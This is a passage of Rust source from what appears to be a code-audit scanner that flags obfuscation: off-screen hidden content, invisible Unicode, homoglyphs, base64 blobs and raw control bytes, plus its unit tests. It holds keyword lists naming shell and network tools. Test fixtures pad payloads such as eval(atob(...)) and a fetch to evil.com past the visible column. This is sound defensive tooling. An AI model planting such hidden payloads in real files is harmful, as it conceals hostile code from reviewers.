pub mod advanced;
pub mod ai_toolchain;
pub mod encoding;
pub mod supply_chain;

use crate::config::ObfuscationConfig;
use crate::event::{AuditFinding, Severity};
use std::path::Path;

// --- Shared infrastructure ---

/// Dangerous function/command names used by multiple rules (3, 5, 13, 14).
pub const DANGEROUS_FUNCS: &[&str] = &[
    "eval",
    "exec",
    "system",
    "require",
    "import",
    "function",
    "settimeout",
    "setinterval",
    "shell_exec",
    "passthru",
    "popen",
    "proc_open",
    "curl",
    "wget",
    "fetch",
];

/// Homoglyph character ranges shared between content scanner and filename scanner.
pub const HOMOGLYPH_RANGES: &[(char, char, &str)] = &[
    ('\u{0410}', '\u{044F}', "Cyrillic"), // А-я (looks like A-a)
    ('\u{0391}', '\u{03C9}', "Greek"),    // Α-ω
];

/// Text file extensions where raw control bytes are never legitimate. Broader
/// than `SOURCE_EXTENSIONS` (which gates byte-level magic checks) so the
/// control-byte rule covers .ts/.tsx/.vue/.md and config formats too.
const TEXT_EXTENSIONS: &[&str] = &[
    "js", "ts", "jsx", "tsx", "mjs", "cjs", "vue", "svelte", "py", "rb", "php", "go", "rs", "java",
    "kt", "swift", "scala", "c", "cc", "cpp", "h", "hpp", "cs", "sh", "bash", "zsh", "fish", "pl",
    "pm", "lua", "r", "dart", "ex", "exs", "clj", "css", "scss", "sass", "less", "sql", "graphql",
    "gql", "html", "htm", "xml", "json", "yaml", "yml", "toml", "ini", "cfg", "conf", "md",
    "markdown", "txt", "rst", "adoc", "csv", "tsv",
];

/// Whether a file's extension marks it as text (control bytes never legitimate).
fn is_text_extension(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|ext| {
            let lower = ext.to_ascii_lowercase();
            TEXT_EXTENSIONS.contains(&lower.as_str())
        })
        .unwrap_or(false)
}

/// Whether the bytes are a real binary format wearing a text extension.
///
/// `.ts` is the offender in practice: it means TypeScript, MPEG transport
/// stream, and (via PyTorch/zip) a model archive. Extension alone can't tell
/// them apart, so rules that assume "text" sniff the content first. Detects by
/// format signature rather than by banning the extension, so obfuscated
/// TypeScript still gets scanned.
pub fn is_binary_content(raw_bytes: &[u8]) -> bool {
    // ponytail: signature + NUL heuristic, no libmagic dep. Add formats as they show up.
    const BINARY_MAGIC: &[&[u8]] = &[
        b"PK\x03\x04",   // zip / jar / pytorch .pt / safetensors-in-zip
        b"PK\x05\x06",   // empty zip
        b"PK\x07\x08",   // spanned zip
        b"\x7FELF",      // ELF
        b"\x89PNG",      // PNG
        b"\xFF\xD8\xFF", // JPEG
        b"GIF87a",
        b"GIF89a",
        b"%PDF",
        b"\x1A\x45\xDF\xA3", // Matroska / WebM
        b"OggS",
        b"\x00\x00\x01\xBA", // MPEG program stream
        b"\x00\x00\x01\xB3", // MPEG video ES
        b"fLaC",
        b"\x89HDF",  // HDF5
        b"\x80\x02", // python pickle protocol 2
    ];
    if BINARY_MAGIC.iter().any(|m| raw_bytes.starts_with(m)) {
        return true;
    }

    // ISO-BMFF (mp4/mov): "ftyp" at offset 4.
    if raw_bytes.len() >= 12 && &raw_bytes[4..8] == b"ftyp" {
        return true;
    }

    // MPEG-TS: 0x47 sync byte every 188 bytes. Check several packets so a
    // TypeScript file that merely starts with 'G' can't match.
    if raw_bytes.first() == Some(&0x47) {
        let packets = (raw_bytes.len() / 188).min(10);
        if packets >= 3 && (0..packets).all(|i| raw_bytes[i * 188] == 0x47) {
            return true;
        }
    }

    false
}

/// Check if a file has one of the given extensions.
pub fn is_language(path: &Path, extensions: &[&str]) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .map(|ext| extensions.iter().any(|e| ext.eq_ignore_ascii_case(e)))
        .unwrap_or(false)
}

/// Compute Levenshtein edit distance between two strings.
pub fn levenshtein(a: &str, b: &str) -> usize {
    let a_len = a.len();
    let b_len = b.len();
    if a_len == 0 {
        return b_len;
    }
    if b_len == 0 {
        return a_len;
    }

    let mut prev: Vec<usize> = (0..=b_len).collect();
    let mut curr = vec![0usize; b_len + 1];

    for (i, ca) in a.chars().enumerate() {
        curr[0] = i + 1;
        for (j, cb) in b.chars().enumerate() {
            let cost = if ca == cb { 0 } else { 1 };
            curr[j + 1] = (prev[j + 1] + 1).min(curr[j] + 1).min(prev[j] + cost);
        }
        std::mem::swap(&mut prev, &mut curr);
    }

    prev[b_len]
}

/// ROT13 decode a string.
pub fn rot13(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            'a'..='m' | 'A'..='M' => (c as u8 + 13) as char,
            'n'..='z' | 'N'..='Z' => (c as u8 - 13) as char,
            _ => c,
        })
        .collect()
}

// --- Existing detection logic ---

/// Patterns that indicate the hidden portion of a long line is actually malicious,
/// not just a normal long SQL statement or seed data array.
const SUSPICIOUS_PATTERNS: &[&str] = &[
    // Code execution / injection
    "eval(",
    "exec(",
    "system(",
    "passthru(",
    "shell_exec(",
    "atob(",
    "btoa(",
    "base64_decode(",
    "base64_encode(",
    "document.write(",
    "innerhtml",
    "outerhtml",
    "importscripts(",
    // Shell commands
    "curl ",
    "wget ",
    "bash ",
    "/bin/sh",
    "/bin/bash",
    "powershell",
    "cmd.exe",
    // XSS / injection
    "<script",
    "javascript:",
    "onerror=",
    "onload=",
    // Hex/unicode escapes (obfuscation)
    "\\x",
    "\\u00",
];

/// Patterns that require word-boundary matching to avoid false positives.
/// These are checked with `has_word_boundary_match` — the pattern must appear as a
/// standalone word (preceded by start-of-string, whitespace, or punctuation).
const WORD_BOUNDARY_PATTERNS: &[&str] = &[
    "nc ", // netcat — but not "ANC", "dance", etc.
    "nc\t",
];

/// Check if any pattern appears as a standalone word in the text.
/// A "word boundary" here means the pattern is at the start of the string or
/// preceded by a non-alphanumeric character.
fn has_word_boundary_match(text: &str, patterns: &[&str]) -> bool {
    for pattern in patterns {
        let mut start = 0;
        while let Some(pos) = text[start..].find(pattern) {
            let abs_pos = start + pos;
            if abs_pos == 0 {
                return true;
            }
            // Check if the preceding character is non-alphanumeric (word boundary)
            let prev_char = text[..abs_pos].chars().next_back().unwrap();
            if !prev_char.is_alphanumeric() && prev_char != '_' {
                return true;
            }
            start = abs_pos + 1;
        }
    }
    false
}

/// File extensions where long lines are expected and hidden-content checks produce false positives.
const NON_EXECUTABLE_EXTENSIONS: &[&str] = &[
    "md", "markdown", "txt", "rst", "adoc", "csv", "tsv", "log", "json", "yaml", "yml", "toml",
    "xml", "html", "htm", "svg", "lock", "sum", "mod", "snap", "png", "jpg", "jpeg", "gif", "ico",
    "woff", "woff2", "ttf", "eot", "map", "min.js", "min.css",
];

fn is_non_executable(path: &Path) -> bool {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    // Check compound extensions like .min.js
    for ext in NON_EXECUTABLE_EXTENSIONS {
        if name.ends_with(&format!(".{}", ext)) {
            return true;
        }
    }
    false
}

/// Detect minified/bundled files where long lines are the norm, not steganography.
/// If any line exceeds 5000 chars, it's bundled/minified code — not a steganographic attack.
fn is_minified(lines: &[&str]) -> bool {
    lines.iter().any(|line| line.len() > 5000)
}

/// Main entry point: scan a file for obfuscation patterns.
///
/// Reads raw bytes first for polyglot detection, then converts to string for
/// line-by-line analysis. Binary files that fail UTF-8 conversion get filesystem
/// checks only (symlinks, filename homoglyphs, dotfiles) then return early.
pub fn scan_file(
    path: &Path,
    obfuscation_config: &ObfuscationConfig,
) -> Result<Vec<AuditFinding>, std::io::Error> {
    let file_path_str = path.to_string_lossy().to_string();
    let mut findings = Vec::new();

    // Filesystem-level checks (work on any file, including binary)
    // Rule 11: Symlink attack
    if let Some(finding) = advanced::check_symlink(path) {
        findings.push(finding);
    }

    // Rule 12: Filename homoglyph
    if let Some(finding) = advanced::check_filename_homoglyph(path) {
        findings.push(finding);
    }

    // Rule 22: Suspicious dotfile
    if let Some(finding) = advanced::check_suspicious_dotfile(path) {
        findings.push(finding);
    }

    // Read raw bytes for polyglot detection
    let raw_bytes = std::fs::read(path)?;

    // Rule 10: Polyglot detection (binary magic bytes in source files)
    if let Some(finding) = advanced::check_polyglot(&raw_bytes, &file_path_str, path) {
        findings.push(finding);
    }

    // Rule 23: Raw control bytes in text source files. Runs on raw bytes before
    // the UTF-8 conversion so it catches NUL (which makes git classify the file
    // binary and blanks it from review) even in otherwise-undecodable files.
    if let Some(finding) = check_control_bytes(&raw_bytes, &file_path_str, path) {
        findings.push(finding);
    }

    // Convert to UTF-8 string; if it fails, the file is binary — return filesystem findings only
    let content = match String::from_utf8(raw_bytes) {
        Ok(s) => s,
        Err(_) => return Ok(findings),
    };

    let max_trailing = obfuscation_config.max_trailing_spaces;
    let steg_column = obfuscation_config.steganographic_column;

    let lines: Vec<&str> = content.lines().collect();
    let skip_hidden_content = is_non_executable(path) || is_minified(&lines);

    // Track PHP heredoc/nowdoc state so rules that key off raw line content
    // (e.g. backtick-exec) can ignore string-literal bodies. Multi-line block
    // comments (Blade `{{-- --}}`, C-style `/* */`) are tracked the same way:
    // their bodies are prose, so backticks there are markdown, not exec.
    let mut heredoc_label: Option<String> = None;
    let mut in_block_comment = false;

    for (i, line) in lines.iter().enumerate() {
        let line_number = i + 1;

        // Update heredoc state. A closing line ends the body; the body covers
        // the lines between the opener and closer (the opener line itself is
        // not body, so detect open after using the current `in_heredoc`).
        let in_heredoc = if let Some(label) = heredoc_label.clone() {
            if advanced::heredoc_closes(line, &label) {
                heredoc_label = None;
            }
            true
        } else {
            if let Some(label) = advanced::heredoc_open_label(line) {
                heredoc_label = Some(label);
            }
            false
        };

        // Update block-comment state. Like heredoc, the opener line itself is
        // not body, so detect open after using the current `in_block_comment`.
        let in_comment_body = if in_block_comment {
            if advanced::block_comment_closes(line) {
                in_block_comment = false;
            }
            true
        } else {
            if advanced::block_comment_opens(line) {
                in_block_comment = true;
            }
            false
        };

        // Both heredoc bodies and block-comment bodies are non-executable text.
        let in_heredoc = in_heredoc || in_comment_body;

        // Inline suppression: previous line contains @sandtrace-ignore or sandtrace:ignore
        if i > 0 {
            let prev = lines[i - 1].to_lowercase();
            if prev.contains("@sandtrace-ignore") || prev.contains("sandtrace:ignore") {
                continue;
            }
        }

        // 1. Excessive trailing whitespace (steganographic payload indicator)
        let trailing_spaces = line.len() - line.trim_end().len();
        // A blank line holding a prefix of a neighbour's indentation is editor
        // auto-indent, not a payload.
        let is_auto_indent = || {
            line.trim().is_empty()
                && [
                    lines[..i].iter().rev().find(|l| !l.trim().is_empty()),
                    lines[i + 1..].iter().find(|l| !l.trim().is_empty()),
                ]
                .into_iter()
                .flatten()
                .any(|l| l.starts_with(*line))
        };
        if trailing_spaces > max_trailing
            && !is_auto_indent()
            && !advanced::ends_inside_string(line)
        {
            findings.push(AuditFinding {
                file_path: file_path_str.clone(),
                line_number: Some(line_number),
                rule_id: "obfuscation-trailing-whitespace".to_string(),
                severity: Severity::High,
                description: format!(
                    "Excessive trailing whitespace ({} spaces) — possible steganographic payload",
                    trailing_spaces
                ),
                matched_pattern: format!("{} trailing spaces", trailing_spaces),
                context_lines: vec![format!(
                    "{}[{} trailing spaces hidden]",
                    line.trim_end(),
                    trailing_spaces
                )],
            });
        }

        // 2. Content past steganographic column (hidden payload past visible area)
        let char_count = line.chars().count();
        if !skip_hidden_content && char_count > steg_column {
            let visible: String = line.chars().take(steg_column).collect();
            let hidden: String = line.chars().skip(steg_column).collect();
            if !hidden.trim().is_empty() {
                let hidden_lower = hidden.to_lowercase();
                let is_suspicious = SUSPICIOUS_PATTERNS.iter().any(|p| hidden_lower.contains(p))
                    || has_word_boundary_match(&hidden_lower, &WORD_BOUNDARY_PATTERNS);

                // If the visible portion has an unclosed HTML tag (< without >),
                // the hidden content is just attribute continuation, not a payload.
                let in_open_html_tag = visible
                    .rfind('<')
                    .map_or(false, |lt| !visible[lt..].contains('>'));

                // Real steganography pads code off-screen: a 20+ blank run between tokens
                // (wider than alignment padding) or a blank visible area. A long string that
                // just runs past the column is not hidden.
                let has_padding_gap = visible.trim().is_empty()
                    || line
                        .trim()
                        .split(|c: char| !c.is_whitespace())
                        .any(|run| run.len() >= 20);

                if is_suspicious && !in_open_html_tag && has_padding_gap {
                    let visible_preview: String = visible.chars().take(80).collect();
                    let hidden_preview: String = hidden.chars().take(80).collect();
                    findings.push(AuditFinding {
                        file_path: file_path_str.clone(),
                        line_number: Some(line_number),
                        rule_id: "obfuscation-hidden-content".to_string(),
                        severity: Severity::Critical,
                        description: format!(
                            "Suspicious hidden content past column {} ({} hidden chars)",
                            steg_column,
                            hidden.len()
                        ),
                        matched_pattern: format!("suspicious content past column {}", steg_column),
                        context_lines: vec![
                            format!("visible: {}...", visible_preview),
                            format!("hidden:  {}", hidden_preview),
                        ],
                    });
                }
            }
        }

        // 3. Zero-width and invisible unicode characters
        check_invisible_chars(line, line_number, &file_path_str, &mut findings);

        // --- New rules: Tier 1 (encoding) ---
        encoding::scan_line(line, line_number, &file_path_str, path, &mut findings);

        // --- New rules: Tier 2 (advanced) ---
        advanced::scan_line(
            line,
            line_number,
            &file_path_str,
            path,
            in_heredoc,
            &mut findings,
        );

        // --- New rules: Tier 3 (supply chain per-line) ---
        supply_chain::scan_line(line, line_number, &file_path_str, path, &mut findings);

        // --- New rules: Tier 4 (AI toolchain per-line) ---
        ai_toolchain::scan_line(line, line_number, &file_path_str, path, &mut findings);
    }

    // 4. Base64-encoded content in unexpected file types
    check_base64_content(&content, &file_path_str, path, &mut findings);

    // 5. Unicode homoglyphs in source code
    check_homoglyphs(&content, &file_path_str, &lines, &mut findings);

    Ok(findings)
}

fn check_invisible_chars(
    line: &str,
    line_number: usize,
    file_path: &str,
    findings: &mut Vec<AuditFinding>,
) {
    let invisible_chars: Vec<(usize, char, &str)> = line
        .char_indices()
        .filter_map(|(idx, ch)| {
            let name = match ch {
                '\u{200B}' => Some("ZERO WIDTH SPACE"),
                '\u{200C}' => Some("ZERO WIDTH NON-JOINER"),
                '\u{200D}' => {
                    // ZWJ between non-ASCII chars is likely emoji (e.g. 👨‍👩‍👧)
                    // Only flag ZWJ between ASCII chars (suspicious injection)
                    let prev_is_ascii = idx > 0
                        && line[..idx]
                            .chars()
                            .next_back()
                            .is_some_and(|c| c.is_ascii());
                    let next_is_ascii = line[idx + ch.len_utf8()..]
                        .chars()
                        .next()
                        .is_some_and(|c| c.is_ascii());
                    if prev_is_ascii && next_is_ascii {
                        Some("ZERO WIDTH JOINER")
                    } else {
                        None // Likely emoji ZWJ sequence
                    }
                }
                // A BOM at the very start of the file is an encoding marker
                // (Visual Studio / .NET templates emit it), not obfuscation.
                '\u{FEFF}' if line_number == 1 && idx == 0 => None,
                '\u{FEFF}' => Some("ZERO WIDTH NO-BREAK SPACE (BOM)"),
                '\u{2060}' => Some("WORD JOINER"),
                '\u{2061}' => Some("FUNCTION APPLICATION"),
                '\u{2062}' => Some("INVISIBLE TIMES"),
                '\u{2063}' => Some("INVISIBLE SEPARATOR"),
                '\u{2064}' => Some("INVISIBLE PLUS"),
                '\u{00AD}' => Some("SOFT HYPHEN"),
                '\u{034F}' => Some("COMBINING GRAPHEME JOINER"),
                '\u{180E}' => Some("MONGOLIAN VOWEL SEPARATOR"),
                '\u{061C}' => Some("ARABIC LETTER MARK"),
                '\u{202A}'..='\u{202E}' => Some("BIDI CONTROL"),
                '\u{2066}'..='\u{2069}' => Some("BIDI ISOLATE"),
                _ => None,
            };
            name.map(|n| (idx, ch, n))
        })
        .collect();

    if !invisible_chars.is_empty() {
        let descriptions: Vec<String> = invisible_chars
            .iter()
            .map(|(idx, _, name)| format!("{} at col {}", name, idx))
            .collect();

        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-invisible-chars".to_string(),
            severity: Severity::Critical,
            description: format!(
                "Invisible/zero-width characters detected: {}",
                descriptions.join(", ")
            ),
            matched_pattern: "invisible unicode".to_string(),
            context_lines: descriptions,
        });
    }
}

fn check_base64_content(
    content: &str,
    file_path: &str,
    path: &Path,
    findings: &mut Vec<AuditFinding>,
) {
    // Only flag base64 in source files (not JSON, YAML configs where it's expected)
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("");
    if matches!(
        ext,
        "json" | "yaml" | "yml" | "toml" | "xml" | "pem" | "crt" | "key"
    ) {
        return;
    }

    let base64_regex = regex::Regex::new(r"(?m)^[A-Za-z0-9+/]{100,}={0,2}$").unwrap();

    for mat in base64_regex.find_iter(content) {
        let line_number = content[..mat.start()].lines().count();

        findings.push(AuditFinding {
            file_path: file_path.to_string(),
            line_number: Some(line_number),
            rule_id: "obfuscation-base64".to_string(),
            severity: Severity::Medium,
            description: format!(
                "Large base64-encoded blob ({} chars) in source file",
                mat.as_str().len()
            ),
            matched_pattern: "base64 blob".to_string(),
            context_lines: vec![format!(
                "{}...",
                &mat.as_str()[..60.min(mat.as_str().len())]
            )],
        });
    }
}

fn check_homoglyphs(
    _content: &str,
    file_path: &str,
    lines: &[&str],
    findings: &mut Vec<AuditFinding>,
) {
    for (i, line) in lines.iter().enumerate() {
        let line_number = i + 1;

        // Inline suppression: previous line contains @sandtrace-ignore or sandtrace:ignore
        if i > 0 {
            let prev = lines[i - 1].to_lowercase();
            if prev.contains("@sandtrace-ignore") || prev.contains("sandtrace:ignore") {
                continue;
            }
        }

        let mut found_homoglyphs = Vec::new();

        let chars: Vec<char> = line.chars().collect();
        // A Latin letter right after a backslash is an escape (\n, \r), not part of a word.
        let is_latin =
            |j: usize| chars[j].is_ascii_alphabetic() && (j == 0 || chars[j - 1] != '\\');

        for (j, &ch) in chars.iter().enumerate() {
            // Only a lookalike spliced into a Latin word (Cyrillic `а` in `paypal`) is
            // suspicious. Greek or Cyrillic text that stands apart (GSM alphabet tables,
            // i18n strings) is not.
            let touches_latin =
                (j > 0 && is_latin(j - 1)) || (j + 1 < chars.len() && is_latin(j + 1));
            if !touches_latin {
                continue;
            }
            for (start, end, script) in HOMOGLYPH_RANGES {
                if ch >= *start && ch <= *end {
                    found_homoglyphs.push(format!("U+{:04X} ({})", ch as u32, script));
                }
            }
        }

        if !found_homoglyphs.is_empty() {
            findings.push(AuditFinding {
                file_path: file_path.to_string(),
                line_number: Some(line_number),
                rule_id: "obfuscation-homoglyph".to_string(),
                severity: Severity::High,
                description: format!(
                    "Unicode homoglyph characters mixed with ASCII: {}",
                    found_homoglyphs.join(", ")
                ),
                matched_pattern: "mixed-script homoglyphs".to_string(),
                context_lines: vec![line.to_string()],
            });
        }
    }
}

/// Rule 23: Raw control bytes in text source files.
///
/// Flags ASCII control bytes outside the allowed set {0x09 TAB, 0x0A LF,
/// 0x0D CR} plus 0x7F DEL. A literal NUL (0x00) is HIGH because git's binary
/// heuristic classifies any file containing one as binary, blanking it from
/// `git diff` and PR review; the rest are MEDIUM. The escape forms (` `,
/// `\x1b`, …) are plain ASCII and never trip this rule.
fn check_control_bytes(raw_bytes: &[u8], file_path: &str, path: &Path) -> Option<AuditFinding> {
    if !is_text_extension(path) || is_binary_content(raw_bytes) {
        return None;
    }

    // First offset seen per byte value, with its line/col, in encounter order.
    let mut seen: Vec<(u8, usize, usize, usize)> = Vec::new();
    let mut line = 1usize;
    let mut col = 1usize;
    // Cache of "this line is suppressed by an @sandtrace-ignore on the line above".
    let mut prev_line_ignored = false;
    let mut line_start = 0usize;
    let mut suppress_current = false;

    for (offset, &b) in raw_bytes.iter().enumerate() {
        if b == b'\n' {
            // Recompute suppression for the *next* line from the line just ended.
            let ended = &raw_bytes[line_start..offset];
            let ended_lower = String::from_utf8_lossy(ended).to_lowercase();
            prev_line_ignored = ended_lower.contains("@sandtrace-ignore")
                || ended_lower.contains("sandtrace:ignore");
            line += 1;
            col = 1;
            line_start = offset + 1;
            suppress_current = prev_line_ignored;
            continue;
        }

        let is_allowed = matches!(b, b'\t' | b'\r' | b'\n');
        let is_control = b < 0x20 || b == 0x7F;
        if is_control && !is_allowed && !suppress_current && !seen.iter().any(|(v, ..)| *v == b) {
            seen.push((b, offset, line, col));
        }

        // Column advances per byte; good enough for ASCII control reporting.
        col += 1;
    }

    if seen.is_empty() {
        return None;
    }

    // NUL is HIGH (forces git binary classification → unreviewable); rest MEDIUM.
    let severity = if seen.iter().any(|(b, ..)| *b == 0x00) {
        Severity::High
    } else {
        Severity::Medium
    };

    let details: Vec<String> = seen
        .iter()
        .map(|(b, offset, line, col)| {
            format!(
                "0x{:02X} at byte {} (line {}, col {})",
                b, offset, line, col
            )
        })
        .collect();

    Some(AuditFinding {
        file_path: file_path.to_string(),
        line_number: seen.first().map(|(_, _, line, _)| *line),
        rule_id: "obfuscation-control-bytes".to_string(),
        severity,
        description: format!(
            "Raw control byte(s) in text file — replace with escape sequence (\\u0000, \\x1b, …): {}",
            details.join(", ")
        ),
        matched_pattern: "raw control byte".to_string(),
        context_lines: details,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn test_obfuscation_config() -> ObfuscationConfig {
        ObfuscationConfig::default()
    }

    #[test]
    fn test_detect_trailing_whitespace() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        // Write a line with 30 trailing spaces
        write!(file, "const x = 1;{}", " ".repeat(30)).unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings.is_empty());
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-trailing-whitespace"));
    }

    #[test]
    fn test_homoglyph_suppressed_by_ignore_comment() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.ts");
        let mut file = std::fs::File::create(&file_path).unwrap();
        write!(
            file,
            "// @sandtrace-ignore\nconst url = `https://p\u{0430}ypal.com`;\n"
        )
        .unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == "obfuscation-homoglyph"),
            "homoglyph finding should be suppressed by @sandtrace-ignore on the previous line"
        );
    }

    #[test]
    fn test_homoglyph_flagged_without_ignore_comment() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.ts");
        let mut file = std::fs::File::create(&file_path).unwrap();
        write!(file, "const url = `https://p\u{0430}ypal.com`;\n").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-homoglyph"));
    }

    #[test]
    fn test_homoglyph_not_flagged_when_standalone() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.php");
        let mut file = std::fs::File::create(&file_path).unwrap();
        // GSM 03.38 alphabet: Greek capitals between non-Latin chars and after \r / \n escapes.
        writeln!(
            file,
            "private const string GSM7 = \"@\\nØø\\rÅå\u{0394}_\u{03A6}\u{0393}\u{039E}Ææ\\n\u{0394}\";"
        )
        .unwrap();
        writeln!(
            file,
            "'70 UCS-2' => [str_repeat('\u{0436}', 70), 'UCS-2', 1],"
        )
        .unwrap();
        writeln!(file, "const text = `\u{03B8} angle \u{03C6} phi`;").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        let homoglyphs: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-homoglyph")
            .collect();
        assert!(homoglyphs.is_empty(), "unexpected: {homoglyphs:?}");
    }

    #[test]
    fn test_nul_byte_flagged_high() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("payload.ts");
        std::fs::write(
            &file_path,
            b"export const SEP = \"\x00\";\nexport const ok = 1;\n",
        )
        .unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        let f = findings
            .iter()
            .find(|f| f.rule_id == "obfuscation-control-bytes")
            .expect("NUL byte should be flagged");
        assert_eq!(f.severity, Severity::High);
        assert!(f.description.contains("0x00"));
    }

    #[test]
    fn test_other_control_byte_flagged_medium() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("a.js");
        // 0x1B (ESC) — control byte, not NUL → MEDIUM.
        std::fs::write(&file_path, b"const x = \"\x1b[31m\";\n").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        let f = findings
            .iter()
            .find(|f| f.rule_id == "obfuscation-control-bytes")
            .expect("ESC byte should be flagged");
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.description.contains("0x1B"));
    }

    #[test]
    fn test_escape_sequence_not_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("a.ts");
        // The 7-char ASCII escape " " must NOT flag — no raw control byte.
        std::fs::write(&file_path, b"export const SEP = \"\\u0000\";\n").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-control-bytes"));
    }

    #[test]
    fn test_control_bytes_allow_tab_lf_cr() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("a.py");
        // TAB indentation + CRLF line endings — all allowed.
        std::fs::write(&file_path, b"def f():\r\n\tx = 1\r\n\treturn x\r\n").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-control-bytes"));
    }

    #[test]
    fn test_control_bytes_multibyte_utf8_clean() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("a.md");
        // Emoji + accented text — multibyte UTF-8, no control bytes.
        std::fs::write(&file_path, "# Héllo 🌍 — façade\nrésumé café\n".as_bytes()).unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-control-bytes"));
    }

    #[test]
    fn test_control_bytes_suppressed_by_ignore_comment() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("a.ts");
        std::fs::write(
            &file_path,
            b"// @sandtrace-ignore\nexport const SEP = \"\x00\";\n",
        )
        .unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(
            !findings
                .iter()
                .any(|f| f.rule_id == "obfuscation-control-bytes"),
            "control-byte finding should be suppressed by @sandtrace-ignore on the previous line"
        );
    }

    #[test]
    fn test_control_bytes_skipped_for_non_text_extension() {
        let dir = tempfile::tempdir().unwrap();
        // A .bin file with a NUL — not a text extension, so not our concern.
        let file_path = dir.path().join("blob.bin");
        std::fs::write(&file_path, b"\x00\x01\x02data").unwrap();

        let findings = scan_file(&file_path, &test_obfuscation_config()).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-control-bytes"));
    }

    #[test]
    fn test_detect_hidden_content() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("test.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        // Write visible content + hidden content past column 200
        let config = test_obfuscation_config();
        let visible = "const x = 1;";
        let padding = " ".repeat(config.steganographic_column - visible.len());
        let hidden = "eval(atob('malicious'))";
        write!(file, "{}{}{}", visible, padding, hidden).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        let hidden_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-hidden-content")
            .collect();
        assert!(!hidden_findings.is_empty());
    }

    #[test]
    fn test_long_line_without_padding_not_flagged() {
        // 272-char message where "bash " lands past column 200 with no whitespace gap
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("loop-github-gate.ts");
        let config = test_obfuscation_config();
        let line = format!(
            "    return `{} is not allowed; pass the script literally (for example bash -c 'x')`;",
            "word ".repeat(config.steganographic_column / 5)
        );
        std::fs::write(&file_path, line).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        assert!(!findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-hidden-content"));
    }

    #[test]
    fn test_hidden_content_on_blank_padded_line_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("index.js");
        let config = test_obfuscation_config();
        let line = format!(
            "{}eval(atob('x'))",
            " ".repeat(config.steganographic_column + 5)
        );
        std::fs::write(&file_path, line).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        assert!(findings
            .iter()
            .any(|f| f.rule_id == "obfuscation-hidden-content"));
    }

    #[test]
    fn test_html_attribute_continuation_not_flagged() {
        // Long <img> tag where onload= sits past the steg column — should NOT flag
        // because the visible portion has an unclosed HTML tag (attribute continuation).
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("cybersecurity.blade.php");
        let mut file = std::fs::File::create(&file_path).unwrap();
        let config = test_obfuscation_config();
        let visible = "<img src=\"https://fast.wistia.com/embed/medias/abc123/swatch\" alt=\"Platform Video\" aria-hidden=\"true\"";
        let padding = " ".repeat(config.steganographic_column - visible.len());
        let hidden = "onload=\"this.parentNode.style.opacity=1;\" />";
        write!(file, "{}{}{}", visible, padding, hidden).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        let hidden_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-hidden-content")
            .collect();
        assert!(
            hidden_findings.is_empty(),
            "onload= inside an open HTML tag is attribute continuation, not a payload"
        );
    }

    #[test]
    fn test_hidden_onload_outside_html_tag_still_flagged() {
        // onload= past the steg column where the visible portion is NOT an open tag — should flag.
        let dir = tempfile::tempdir().unwrap();
        let file_path = dir.path().join("suspicious.js");
        let mut file = std::fs::File::create(&file_path).unwrap();
        let config = test_obfuscation_config();
        let visible = "const x = 1;";
        let padding = " ".repeat(config.steganographic_column - visible.len());
        let hidden = "onload=\"fetch('https://evil.com')\"";
        write!(file, "{}{}{}", visible, padding, hidden).unwrap();

        let findings = scan_file(&file_path, &config).unwrap();
        let hidden_findings: Vec<_> = findings
            .iter()
            .filter(|f| f.rule_id == "obfuscation-hidden-content")
            .collect();
        assert!(
